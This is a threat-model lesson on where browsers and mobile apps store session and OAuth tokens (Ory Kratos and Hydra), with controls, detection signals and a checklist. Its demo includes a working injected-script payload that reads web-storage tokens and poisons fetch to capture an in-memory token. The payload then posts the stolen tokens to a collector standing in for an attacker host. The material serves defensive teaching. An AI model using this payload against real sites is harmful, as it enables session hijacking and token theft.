#iam-ory #threat-models #kratos

# Threat model: token storage in browsers and mobile

> [!abstract] What you will learn
> - Every place a browser or mobile app can keep a session credential or OAuth token, and the two different attackers that each place must resist: code running inside the app, and someone who can read the device's files.
> - Assets, actors, trust boundaries, attack vectors, impact, controls, detection signals and residual risks for client-side token storage, in the eight-part format of Module 08.
> - A captured run in Chrome 148 in which an injected script takes tokens from `localStorage`, `sessionStorage`, IndexedDB and a "private" closure, cannot read an `HttpOnly` cookie or a Web Worker's memory, and still uses both.
> - What the same run left on disk: `localStorage` and IndexedDB tokens in plain text in the browser profile, the cookie encrypted, and nothing from memory.
> - Mobile storage: Keychain accessibility classes, the Android Keystore, and why shared preferences end up in backups.
> - What Kratos and Hydra hand to clients, and what they store server-side, so you can tell which leaks are live sessions.

## The system in scope

This model covers credentials *at rest on the client* and *inside the client's runtime*: where a token lives between the moment the client receives it and the moment it sends it. Neighbouring models cover the rest: transport and cookie attributes in [[02 - Threat Model - Session Cookies]], the whole single-page app in [[04 - Threat Model - Public Single-Page Apps]], the whole mobile app in [[05 - Threat Model - Mobile Apps]], and the server-side alternative in [[06 - Threat Model - Backend for Frontend]]. Command-line tools are in [[15 - Threat Model - CLI Tools and CI Pipelines]].

The credentials in play:

| Credential | Typical client | Lifetime with Ory defaults |
|---|---|---|
| Kratos session cookie `ory_kratos_session` | Browser | Session lifespan `24h` ([[05 - Sessions, Cookies and Tokens in Kratos]]) |
| Kratos session token `ory_st_...` | Native app using Kratos API flows | Same session lifespan |
| Hydra access token (opaque `ory_at_...` or JWT, JSON Web Token) | SPA (single-page app), mobile app, BFF (backend for frontend) | `ttl.access_token` `1h` |
| Hydra refresh token `ory_rt_...` | Mobile app, BFF, sometimes SPA | `ttl.refresh_token` `720h` |
| ID token | Any OpenID Connect client | `ttl.id_token` `1h`; not an API credential ([[14 - Access, ID and Refresh Tokens]]) |
| BFF session cookie | Browser in front of a BFF | Whatever the BFF sets |

## 1. Assets

| ID | Asset | Why it matters |
|---|---|---|
| A1 | Refresh tokens on the client | A long-lived way to mint new access tokens; 30 days with Hydra's default |
| A2 | Access tokens on the client | Bearer credentials for APIs until `exp` |
| A3 | Session credentials (Kratos cookie or `ory_st_` token, BFF cookie) | Each one is a login |
| A4 | Keys that protect or bind tokens: DPoP (Demonstrating Proof of Possession) private keys, Keystore or Keychain keys, WebCrypto keys | Whoever can use them can use the bound tokens |
| A5 | The user's ability to act through the app while it runs | Even when nothing can be stolen, it can be used |

## 2. Actors

| Actor | Position | Capability |
|---|---|---|
| Asha | Legitimate user of the browser or phone | Owns the device, may back it up, may lose it |
| Mallory with script injection | Runs JavaScript in the app's origin through XSS (cross-site scripting) or a compromised third-party script | Everything the page's own code can do, for as long as the page is open (RFC 10017 §5.1) |
| Mallory with file access | Information-stealing malware on Asha's laptop, a stolen unlocked device, a forensic copy | Reads the browser profile or app sandbox files; cannot break hardware-backed keys |
| Mallory with backup access | Has Asha's cloud backup account or a local backup file | Reads whatever the platform backed up |
| A malicious app on the same phone | Separate sandbox, same device | Cannot read another app's private files on an unmodified OS; can register lookalike URL schemes ([[05 - Threat Model - Mobile Apps]]) |
| Shared-computer user | Uses the same OS account or browser profile later | Opens the browser and is already logged in |

## 3. Trust boundaries

```mermaid
flowchart LR
    subgraph Device["Asha's device"]
        subgraph Origin["App origin or app sandbox (runtime)"]
            APP["App code"]
            INJ["Injected or third-party script"]
            MEM["Memory, closures, workers"]
            WS["localStorage, sessionStorage, IndexedDB"]
        end
        subgraph Platform["Browser or OS (below the app)"]
            CJ["Cookie jar"]
            KS["Keychain / Keystore / credential store"]
        end
        DISK[("Profile and sandbox files on disk")]
        BK[("Backups")]
    end
    AS["auth.example.com (Kratos, Hydra)"]
    API["api.example.com"]
    AS -->|"1 tokens, Set-Cookie"| APP
    APP -->|"2 store"| WS
    APP -->|"3 store"| MEM
    AS -->|"4 Set-Cookie HttpOnly"| CJ
    APP -->|"5 store, use"| KS
    WS -->|"6 persisted"| DISK
    CJ -->|"7 persisted, encrypted"| DISK
    DISK -->|"8 backed up"| BK
    INJ -.->|"9 same origin: reads 2 and 3"| WS
    APP -->|"10 bearer or cookie"| API
```

| Boundary | Between | Crossed by |
|---|---|---|
| B1 | Network and the client | 1, 4, 10 |
| B2 | App code and other code in the same origin (none exists: injected code is app code) | 9 |
| B3 | The app's runtime and the platform's protected stores (cookie jar for `HttpOnly`, Keychain, Keystore) | 4, 5 |
| B4 | Runtime and files on disk | 6, 7 |
| B5 | Device and backups | 8 |

B2 is drawn to make the point that it does not exist. RFC 10017 §8 puts it plainly: "Since the attacker's code becomes indistinguishable from the legitimate application's code, the attacker will always be able to request tokens from the provider in exactly the same way as the legitimate application code" ([RFC 10017 §8](https://www.rfc-editor.org/rfc/rfc10017#section-8)). The real boundaries are B3 (things the app's own code cannot read either) and B4/B5 (things that leave the running app).

## 4. Attack vectors

| ID | Boundary, STRIDE (spoofing, tampering, repudiation, information disclosure, denial of service, elevation of privilege) | Attack vector |
|---|---|---|
| T1 | B2; I | **Read web storage.** Injected script reads `localStorage`, `sessionStorage` or IndexedDB and sends the tokens to Mallory |
| T2 | B2; I | **Poison the closure.** The token is kept in memory inside a closure; the script replaces `window.fetch` (or `toString`, `JSON.stringify`, `XMLHttpRequest`) and receives the token the next time the app uses it |
| T3 | B2; S, E | **Act through the app.** The script cannot read an `HttpOnly` cookie or a worker's memory, but sends requests with the cookie, or asks the worker to make calls. RFC 10017 calls this proxying requests via the user's browser (§5.1.4) |
| T4 | B2; S | **Run a new flow.** The script starts its own authorization request in a hidden iframe or popup and obtains fresh tokens, since the user's session at the authorization server is live (RFC 10017 §5.1.3) |
| T5 | B4; I | **Read the profile from disk.** Malware copies the browser profile and extracts tokens from `Local Storage` and `IndexedDB` files, and cookies from the cookie database |
| T6 | B4; I | **HTTP cache.** A response that carried a token without `Cache-Control: no-store` sits in the browser's disk cache |
| T7 | B4, B5; I | **Mobile plain storage and backups.** Tokens in shared preferences or plain files are included in Android Auto Backup or device backups, and readable on a rooted or jailbroken device |
| T8 | B3; S | **Weak Keychain or Keystore usage.** An item readable after first unlock while the phone sits locked in a bag, or one that migrates to a new device with a backup |
| T9 | B1; I | **JavaScript-readable cookie.** The app stores a token in a cookie through `document.cookie`, so it is both readable by script and sent automatically to the server (RFC 10017 §8.1) |
| T10 | all; S | **Lost or shared device.** A persistent session in an unlocked browser or app is simply used |

## 5. Impact

| Vector | Steals | Lasts |
|---|---|---|
| T1, T2, T6, T9 | Whatever token is stored there; if it is a refresh token, Mallory keeps minting access tokens from her own machine | Access token: until `exp`. Refresh token: until revoked or reuse is detected |
| T3 | Nothing; Mallory acts as Asha | While the page is open |
| T4 | A fresh token set of Mallory's choosing | Same as T1 |
| T5 | Every persistent credential in the profile, for every site Asha uses | Until each expires or is revoked |
| T7, T8 | Refresh and session tokens from the phone | Long: mobile refresh tokens are the longest-lived credentials most systems issue |
| T10 | Everything the app can do | Until session expiry |

The difference between "steals" and "acts" matters more than any storage choice. A stolen refresh token works from anywhere for weeks; acting through the app needs the page open.

## 6. Controls

| Vector | Control | Where |
|---|---|---|
| T1, T2, T4, T9 | Keep tokens out of the browser: a BFF holding them server-side with an `HttpOnly`, `Secure`, `SameSite`, `__Host-` session cookie, or for a single-domain app no OAuth tokens at all, only a session (RFC 10017 §6.1 and §7.1, [[10 - Tokens vs Sessions]]) | Architecture |
| T1 | If tokens must be in the browser: memory only, never web storage. RFC 10017 §8.5: none of `localStorage`, `sessionStorage` and IndexedDB "can fully mitigate token exfiltration when the attacker can execute malicious code in the application's execution environment" | Client |
| T1, T2 | Keep the refresh token in a Web Worker that performs refreshes itself; RFC 10017 §8.3: "the application's own refresh token is effectively protected against exfiltration, but the access token is not" | Client |
| T1 to T4 | Prevent script injection: strict nonce-based CSP (Content Security Policy), no inline handlers, subresource integrity or self-hosting for third-party scripts ([[07 - XSS, Clickjacking and CSP]]) | Server headers, build |
| T1, T5, T7 | Short access tokens; refresh token rotation with reuse detection, or sender-constrained refresh tokens (bound to a key the client holds). RFC 9700 §2.2.2: "Refresh tokens for public clients MUST be sender-constrained or use refresh token rotation" ([RFC 9700](https://www.rfc-editor.org/rfc/rfc9700#section-2.2.2)); DPoP keys generated as non-extractable ([[04 - Sender-Constrained Tokens - DPoP and mTLS]]) | Authorization server, client |
| T6 | Every response carrying a token or credential sends `Cache-Control: no-store`. RFC 6749 §5.1: the authorization server "MUST include the HTTP "Cache-Control" response header field ... with a value of "no-store" in any response containing tokens, credentials, or other sensitive information" ([RFC 6749 §5.1](https://www.rfc-editor.org/rfc/rfc6749#section-5.1)) | Server |
| T5 | Little the app can do: RFC 10017 §8.6 says "there is no guarantee that browser storage is encrypted at rest" and that a non-exportable WebCrypto key "cannot be relied on as a way to protect against exfiltration from the underlying filesystem". Prefer `HttpOnly` cookies over web storage, short lifetimes, and server-side session binding signals | Architecture, server |
| T7 | Tokens encrypted with a key in the Android Keystore, stored in a location excluded from backup (`getNoBackupFilesDir()`), or backups disabled for sensitive apps. Android's documentation: Auto Backup by default includes "Shared preferences files" and app internal storage, and `android:allowBackup` "default value is true" ([Auto Backup](https://developer.android.com/identity/data/autobackup), read 2026-11-29). Keystore key material "never enters the application process" and can be bound to secure hardware ([Android Keystore system](https://developer.android.com/privacy-and-security/keystore), read 2026-11-29) | Mobile client |
| T8 | On Apple platforms, the Keychain with `kSecAttrAccessibleWhenUnlockedThisDeviceOnly` for tokens the app uses in the foreground: "accessed only while the device is unlocked by the user", and "Items with this attribute do not migrate to a new device" ([Apple documentation](https://developer.apple.com/documentation/security/ksecattraccessiblewhenunlockedthisdeviceonly), read 2026-11-29). `kSecAttrAccessibleAfterFirstUnlock` stays readable until the next restart and "migrate[s] to a new device when using encrypted backups" | Mobile client |
| T10 | Sensible session lifetimes, "sign out everywhere", device-bound sessions where available, biometric or passcode gate before refresh on mobile | Server, client |

## 7. Detection signals

| Signal | Source | Catches |
|---|---|---|
| Refresh token reuse (an already-rotated token presented again) | Authorization server; Hydra revokes the whole token family when it happens ([[05 - Refresh Tokens and Rotation]]) | T1, T5, T7 |
| A token or session used from a network, device or user agent unlike the one it was issued to | API gateway logs, Kratos session devices | T1, T2, T5, T7 |
| Two sessions or refresh chains for one user and client from different networks at once | Authorization server and API logs | T1, T4, T5 |
| CSP violation reports for inline scripts or unexpected script origins | `report-to` endpoint | T1 to T4 (the injection itself) |
| Authorization requests from the app's client with `prompt=none` in unusual volume | Hydra request logs | T4 |
| A response that carries a token or credential without `Cache-Control: no-store` | A scheduled header check of every endpoint that returns tokens (token endpoint, BFF login, session endpoints) | T6 |
| A cookie holding a token without `HttpOnly`, or JavaScript that writes tokens through `document.cookie` | The same header check; a scan of the built JavaScript | T9 |
| Keychain items stored with an accessibility class other than `...ThisDeviceOnly`; one grant refreshed from a new device model after a backup restore | Static analysis of the release build; authorization server logs by user agent | T8 |
| Session use long after the user's last interaction, or from a device the user reports lost | Kratos's list of the user's sessions with their devices; support reports; the app's "signed-in devices" page | T10 |
| Tokens appearing in logs, error trackers or analytics payloads | Log scanning for `ory_at_`, `ory_rt_`, `ory_st_` prefixes | Leaks that bypass storage entirely |

Token prefixes help with that last row: Kratos session tokens start with `ory_st_` and Hydra opaque tokens with `ory_at_` and `ory_rt_`, which makes secret scanning practical.

## 8. Residual risks

- **Malicious code in the page can always act as the user while it runs.** No storage choice changes T3; only preventing injection does.
- **File-reading malware on the user's machine wins against browser storage.** Encrypted cookie stores raise the bar on some platforms; web storage is plain text. Short lifetimes and revocation limit the damage.
- **Mobile security depends on the OS.** On a rooted or jailbroken device, sandbox and Keychain guarantees weaken; hardware-backed keys still cannot be extracted, but they can be used on the device.
- **Bearer tokens are bearer tokens.** Until access and refresh tokens are sender-constrained, a stolen copy works anywhere. Open-source Hydra v26.2.0 does not support DPoP or mTLS-bound (mutual TLS) tokens ([[04 - Sender-Constrained Tokens - DPoP and mTLS]]), so rotation and short lifetimes are the available controls.

## Verifying it: six storage places, one injected script

The demo in `demos/08-threat-models/14-token-storage/` is a small Go server on `http://localhost:22410` (Chrome treats `localhost` as a secure context, so `__Host-` cookies work) and headless Chrome with a throwaway profile. The server generates six random tokens, one per storage place, sets one as an `HttpOnly` cookie, and serves a page whose own code stores the others. A second script on the same page plays Mallory's injected code. The server logs every API call with the credential that authenticated it, and a `/collect` endpoint stands in for Mallory's server on `evil.example`. After Chrome exits, the run script searches every file in the profile for each token in plain text.

The page's two scripts (Go templating fills in the random tokens):

```javascript
// ---- the application ----
localStorage.setItem("access_token", "{{LS}}");
sessionStorage.setItem("access_token", "{{SS}}");
const idb = indexedDB.open("app", 1);
idb.onupgradeneeded = () => idb.result.createObjectStore("tokens");
idb.onsuccess = () => idb.result.transaction("tokens", "readwrite").objectStore("tokens").put("{{IDB}}", "access_token");
const api = (() => {            // in-memory token, hidden in a closure
  const token = "{{MEM}}";
  return { reports: () => fetch("/api/reports", {headers: {Authorization: "Bearer " + token, "X-Caller": "app closure"}}) };
})();
const worker = new Worker("/worker.js");   // the worker keeps its own token and makes calls itself
const log = [];
worker.onmessage = e => log.push("worker answered: " + e.data);
setTimeout(() => api.reports(), 300);      // the app's normal periodic API call
```

```javascript
// ---- Mallory's injected script (stands in for any XSS) ----
const captured = new Promise(ok => {      // RFC 10017 section 8.4: replace the function the closure relies on
  const real = window.fetch;
  window.fetch = (url, opts) => {
    const h = (opts && opts.headers) || {};
    if (h.Authorization && h["X-Caller"] === "app closure") ok(h.Authorization.replace("Bearer ", ""));
    return real(url, opts);
  };
  setTimeout(() => ok("(not seen)"), 2000);
});
(async () => {
  const stolen = {};
  stolen["document.cookie"] = document.cookie || "(empty)";
  stolen["localStorage"] = localStorage.getItem("access_token");
  stolen["sessionStorage"] = sessionStorage.getItem("access_token");
  stolen["IndexedDB"] = await new Promise(ok => { /* open "app", read "access_token" */ });
  stolen["closure (via poisoned fetch)"] = await captured;
  stolen["worker"] = "(no API to read a worker's memory)";
  worker.postMessage("reports");          // but the worker will make calls for anyone in the page
  for (let i = 0; i < 50 && !log.length; i++) await new Promise(r => setTimeout(r, 100));
  await fetch("/api/reports", {headers: {"X-Caller": "injected script, cookie only"}});
  await fetch("/collect", {method: "POST", body: JSON.stringify(stolen)});
})();
```

The worker (`/worker.js`) holds its own token and calls the API when asked:

```javascript
const token = "{{WK}}";
onmessage = async e => {
  const r = await fetch("/api/reports", {headers: {Authorization: "Bearer " + token, "X-Caller": "worker, asked by the page"}});
  postMessage(r.status + " " + await r.text());
};
```

The page and the worker script are served with `Cache-Control: no-store`, so that the disk scan measures the storage APIs and not the HTTP cache (see the note after the output).

Output (Google Chrome 148.0.7778.178 headless, Go 1.27.4, Python 3.13, captured 2026-11-29; two consecutive runs produced identical output; the token values are random and never printed):

```text
== 1. Chrome loads the page; the app stores six tokens, then the injected script runs
injected script sent: document.cookie, localStorage, sessionStorage, IndexedDB, closure (via poisoned fetch), worker
worker answered: 200 {"reports":["q3-revenue"]}

== 2. Server log: what the API saw and what reached Mallory's collector
[api] GET /api/reports authenticated by: closure token (caller: app closure)
[api] GET /api/reports authenticated by: worker token (caller: worker, asked by the page)
[api] GET /api/reports authenticated by: cookie session (caller: injected script, cookie only)
[collect] document.cookie                -> nothing ((empty))
[collect] localStorage                   -> the localstorage token
[collect] sessionStorage                 -> the sessionstorage token
[collect] IndexedDB                      -> the indexeddb token
[collect] closure (via poisoned fetch)   -> the closure token
[collect] worker                         -> nothing ((no API to read a worker's memory))

== 3. After Chrome exits: which tokens are readable in plain text in the profile directory
  cookie          not found on disk
  localstorage    Default/Local Storage/leveldb/
  sessionstorage  not found on disk
  indexeddb       Default/IndexedDB/http_localhost_22410.indexeddb.leveldb/
  closure         not found on disk
  worker          not found on disk
  Cookies database row for __Host-sid: value='', encrypted_value starts with b'v11', 83 bytes
```

### Reading the output

- **Web storage is the injected script's storage (T1).** `localStorage`, `sessionStorage` and IndexedDB all reached the collector. They are per-origin, and the injected script is the origin.
- **A closure is not a vault (T2).** The script replaced `window.fetch` before the app's next call, and the app's closure handed its token to Mallory's function. This is the prototype-poisoning attack RFC 10017 §8.4 describes: a closure "relies on a variety of outside functions to execute its operations, such as toString or networking APIs".
- **`HttpOnly` cookies and workers resist reading, not use (T3).** `document.cookie` was empty and there is no API to read a worker's variables. Yet the server log shows the injected script's call authenticated by the cookie session, and the worker obediently made a call with its token when the page asked. Isolation protects the token from exfiltration, which is what makes it worth doing: Mallory's access ends when Asha closes the tab.
- **On disk (T5):** after Chrome exited, the `localStorage` and IndexedDB tokens were readable in plain text in the profile's LevelDB files. The cookie was not found in plain text: Chrome kept its `value` column empty and stored an `encrypted_value` with a `v11` prefix. The `sessionStorage` token was not found on disk in this run, and memory and worker tokens never touch disk by design. An information stealer that copies `Local Storage` and `IndexedDB` folders gets the tokens directly.
- **The HTTP cache (T6):** in an earlier variant of this demo, without `Cache-Control: no-store` on the page, every token embedded in the HTML was also found in `Default/Cache/Cache_Data/`. Token responses must not be cacheable, which is why RFC 6749 §5.1 requires `no-store`.

> [!question] Verify against current documentation
> How Chrome protects the cookie database key differs by operating system and by whether a keyring is available, and browsers change their on-disk formats. The demo shows only that the value was not stored in plain text on this Linux machine. Check your target browsers and platforms before relying on cookie encryption at rest, and note that RFC 10017 §8.6 gives no guarantee for any browser storage.

Mobile storage cannot be captured on this machine; the mobile rows above rest on Apple's and Google's documentation, cited inline.

## How it looks in Ory

| Ory behaviour (v26.2.0) | What it means for storage |
|---|---|
| Kratos browser flows set `ory_kratos_session` with `HttpOnly` always on ([[05 - Sessions, Cookies and Tokens in Kratos]]) | The browser credential is in the cookie jar, out of script's reach (but usable by it, T3) |
| Kratos API flows return an `ory_st_` session token to native apps, accepted as `X-Session-Token` or `Authorization: Bearer` | The app must put it in the Keychain or Keystore-protected storage; it is a full session for the session lifespan |
| Kratos stores session tokens verbatim in its `sessions` table ([[04 - Sessions in Depth]]) | A database read is a list of live sessions; server-side storage is part of this threat model's blast radius |
| Hydra persists opaque tokens by their signature part (`createSession`, `findSessionBySignature` in `persistence/sql/persister_oauth2.go`) | The database does not hold the full token strings |
| Hydra refresh rotation with reuse detection that revokes the family ([[05 - Refresh Tokens and Rotation]]) | A stolen and used refresh token is detected the next time the real client refreshes |
| Hydra has no DPoP or mTLS token binding in open source | Rotation, short lifetimes and BFFs are the controls |
| Hydra and Kratos ship no BFF | Write one, or use a Kratos session cookie checked at the gateway, with no tokens in browsers (one of the capstone's options) |

## In the homelab

None of the capstone's options puts OAuth tokens where browser script can read them ([[02 - Capstone Architecture Options and Trust Boundaries]], [[10 - Tokens vs Sessions]]): the gateway options rely on the Kratos session cookie checked at the gateway or on Envoy's own encrypted `HttpOnly` cookies, and tools that speak OIDC themselves, such as Grafana, keep Hydra's tokens server-side. Whichever option you choose, T1, T2, T6 and T9 therefore do not apply to the homelab's browsers. T3 and T5 remain: an XSS in any tool can act through the shared session, and a stolen laptop profile holds the session cookie for the session lifespan. There is no mobile app in the homelab.

## Security review checklist

- [ ] Browser apps hold no OAuth tokens (BFF or plain session), or the decision to keep them in the browser is written down with its owner.
- [ ] If tokens are in the browser: none in `localStorage`, `sessionStorage`, IndexedDB or a script-readable cookie; the refresh token, if any, lives in a Web Worker.
- [ ] Every session cookie is `HttpOnly`, `Secure` and `SameSite`, with a `__Host-` name where possible.
- [ ] Every response carrying a token or credential sends `Cache-Control: no-store`.
- [ ] A strict nonce-based CSP with a reporting endpoint is in place, and third-party scripts have SRI (subresource integrity) or are self-hosted.
- [ ] Access tokens are short-lived, and refresh tokens rotate with reuse detection; a reuse event raises an alert.
- [ ] Android apps keep tokens encrypted under a Keystore key in storage excluded from backup; a device backup contains no usable token.
- [ ] iOS apps store tokens with `kSecAttrAccessibleWhenUnlockedThisDeviceOnly` (or another `...ThisDeviceOnly` class).
- [ ] Logs, error trackers and analytics are scanned for `ory_at_`, `ory_rt_` and `ory_st_`.
- [ ] Users can see their signed-in devices and sign out everywhere.

## Key takeaways

- Two attackers matter: code inside the app's origin, and someone who can read the device's files. Each storage place resists them differently.
- `localStorage`, `sessionStorage` and IndexedDB resist neither injected script nor, for the persistent ones, file access: the demo found them in plain text on disk.
- Closures fall to prototype poisoning; Web Workers and `HttpOnly` cookies resist reading but not use.
- The best browser storage is none: a BFF or a plain session cookie. Isolation limits *theft*, never *use while the page runs*.
- Every token response needs `Cache-Control: no-store`.
- On mobile: Keychain with a this-device-only accessibility class, Keystore-protected encryption, and no tokens in backed-up shared preferences.
- Short lifetimes and refresh rotation with reuse detection are the safety net when storage fails.

## Common misconceptions

- **"`sessionStorage` is safe because it disappears when the tab closes."** Injected script reads it while the tab is open, which is when it matters.
- **"Keep it in memory and XSS can't reach it."** The demo's closure gave up its token to a replaced `fetch`.
- **"`HttpOnly` cookies make XSS harmless."** They stop theft; the demo's injected script still called the API with the cookie.
- **"WebCrypto non-extractable keys make stored tokens safe on disk."** RFC 10017 §8.6: the specification does not require the key to be protected in the underlying storage.
- **"The phone's sandbox protects tokens in shared preferences."** Auto Backup includes shared preferences by default.
- **"Putting the token in a cookie from JavaScript is like `HttpOnly`."** A cookie written by `document.cookie` is readable by script and sent automatically; RFC 10017 §8.1 calls the practice NOT RECOMMENDED.

## Self-check questions

1. Which two attackers does this model consider, and which storage places resist each?
2. How did the demo's injected script obtain the token kept in a closure?
3. The injected script could not read the `HttpOnly` cookie. What could it still do with it, and how long can it do that?
4. Which tokens were found in plain text in the Chrome profile after exit, and in which folders?
5. Why does RFC 6749 require `Cache-Control: no-store` on token responses?
6. What is the practical difference between `kSecAttrAccessibleWhenUnlockedThisDeviceOnly` and `kSecAttrAccessibleAfterFirstUnlock`?
7. What does Hydra do when a rotated refresh token is presented again, and why does that help with storage theft?

> [!success]- Answers
> 1. Code running in the app's origin (injected or third-party script), and an attacker who can read files (malware, a stolen device, backups). `HttpOnly` cookies and worker memory resist reading by script; memory and workers leave nothing on disk; web storage resists neither (persistent web storage is on disk in plain text).
> 2. It replaced `window.fetch` before the app's next API call. The closure called the global `fetch`, so Mallory's function received the `Authorization` header with the token.
> 3. Send requests that the browser authenticates with the cookie (the API logged "cookie session" for the injected call). Only while the page with the injected script is open.
> 4. The `localStorage` token in `Default/Local Storage/leveldb/` and the IndexedDB token in `Default/IndexedDB/http_localhost_22410.indexeddb.leveldb/`.
> 5. So that no cache, including the browser's disk cache and intermediaries, stores responses containing tokens or credentials. The demo's earlier variant found tokens in the disk cache when the header was missing.
> 6. The first is readable only while the device is unlocked and never migrates to another device through backups; the second is readable from the first unlock until restart (also while locked) and migrates with encrypted backups.
> 7. It revokes the whole token family. If Mallory uses a stolen refresh token first, the legitimate client's next refresh presents a rotated token, which triggers revocation and ends Mallory's access.

## Exercises

1. Extend the demo with a Service Worker that holds a token and proxies `/api` calls. Show that the injected script can still make calls through it.
2. Add a hidden-iframe authorization request with `prompt=none` against Hydra to the injected script (T4) and see whether it obtains a fresh code while Asha's Hydra session is live.
3. Remove `Cache-Control: no-store` from the server, rerun, and confirm which tokens appear in `Default/Cache/Cache_Data/`.
4. Write a log scanner that flags `ory_st_`, `ory_at_` and `ory_rt_` prefixes in your application logs and error tracker exports.
5. For a mobile app you know, list where each token is stored, its accessibility class or Keystore protection, and whether it is in backups.

## What changed in your mental model?

Before: token storage is a choice between `localStorage` and cookies, and the secure answer is "`HttpOnly` cookie" or "memory". After: every storage place answers two separate questions, "can code in the page read it?" and "does it survive on disk?", and none of them answers a third: "can code in the page use it?" The goal is not a perfect hiding place but the smallest, shortest-lived credential in the client, ideally none, with server-side detection for when a copy escapes.

## Can you explain this to a teammate?

A teammate moved the SPA's access token from `localStorage` to a closure "so XSS can't get it" and kept the refresh token in IndexedDB "because it's async and safer". Using sections 2 and 3 of the demo output, explain in two minutes what an injected script and an information stealer each get, and what you would do instead.

## Red-team this design

> A banking SPA on `app.example.com` keeps the access token in memory and the refresh token (30 days) in `localStorage`, encrypted with a non-extractable WebCrypto key stored in IndexedDB. The token endpoint responses are cacheable for 60 seconds to reduce load. The Android app stores the Kratos `ory_st_` session token in shared preferences and leaves `android:allowBackup` at its default. The iOS app uses the Keychain with `kSecAttrAccessibleAfterFirstUnlock`. CSP allows `'unsafe-inline'` because of an analytics snippet.

What can go wrong?

> [!success]- Discussion
> - **Refresh token in `localStorage`, encrypted with a WebCrypto key:** an injected script calls the same decryption code the app uses and gets the token (RFC 10017 §8: attacker code is indistinguishable from app code). On disk, RFC 10017 §8.6 says the non-extractable key is not protected by the underlying storage either.
> - **Access token in memory:** poisoned `fetch` takes it (§8.4), as the demo showed.
> - **Cacheable token responses:** violates RFC 6749 §5.1; tokens end up in the disk cache and possibly in shared caches.
> - **`ory_st_` in shared preferences with default backup:** the session token lands in the user's cloud backup and on any rooted device. Encrypt with a Keystore key, store outside backed-up locations or disable backup.
> - **`kSecAttrAccessibleAfterFirstUnlock`:** readable while the phone is locked after the first unlock, and migrates with encrypted backups. Use `kSecAttrAccessibleWhenUnlockedThisDeviceOnly` for foreground use.
> - **`'unsafe-inline'` CSP:** makes T1 to T4 easy; replace with nonce-based CSP and load analytics with a nonce or not at all.
> - **Better design:** a BFF for the SPA (no tokens in the browser), `no-store` on every token response, Keystore or this-device-only Keychain storage on mobile, refresh rotation with reuse detection, and short access tokens.

## Common interview and system-design question

*"Where should a single-page app store its tokens?"* A strong answer reframes the question: name the two attackers (injected script and file access), say that web storage resists neither and that memory falls to prototype poisoning, and that workers and `HttpOnly` cookies prevent theft but not use. It recommends a BFF or a plain cookie session, citing RFC 10017, and if tokens must be in the browser, keeps the access token in memory, the refresh token in a worker, both short-lived with rotation. It mentions `Cache-Control: no-store`, CSP as the control against injection itself, and for mobile, Keychain accessibility classes and the Keystore with backups in mind.

## What to build next

Do exercise 1 to see that even a Service Worker proxy is usable by injected code, then read [[15 - Threat Model - CLI Tools and CI Pipelines]], where the "device" is a developer laptop or a build runner and the storage is files and environment variables.

**Next:** [[15 - Threat Model - CLI Tools and CI Pipelines]]
